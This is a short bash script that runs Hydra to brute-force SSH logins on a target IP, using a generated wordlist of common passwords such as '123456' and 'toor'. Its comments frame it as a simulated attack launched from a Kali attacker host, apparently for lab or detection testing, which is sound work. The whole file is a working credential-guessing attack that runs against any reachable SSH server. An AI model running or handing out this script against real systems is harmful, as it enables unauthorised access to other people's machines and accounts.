#!/bin/bash
# Simulates a brute-force SSH login attempt against the target host.
# Run from an attacker host (e.g. Kali Linux) on the same network as the target.
#
# Usage: ./hydra_brute_force.sh <target-ip> <username>

TARGET_IP="${1:-192.168.1.100}"
USERNAME="${2:-user}"
WORDLIST="pass.txt"

if [ ! -f "$WORDLIST" ]; then
  cat > "$WORDLIST" <<EOF
123456
password
admin
toor
qwerty
letmein
EOF
fi

echo "[*] Running Hydra brute-force test against ${TARGET_IP} as user '${USERNAME}'"
hydra -l "$USERNAME" -P "$WORDLIST" ssh://"$TARGET_IP"
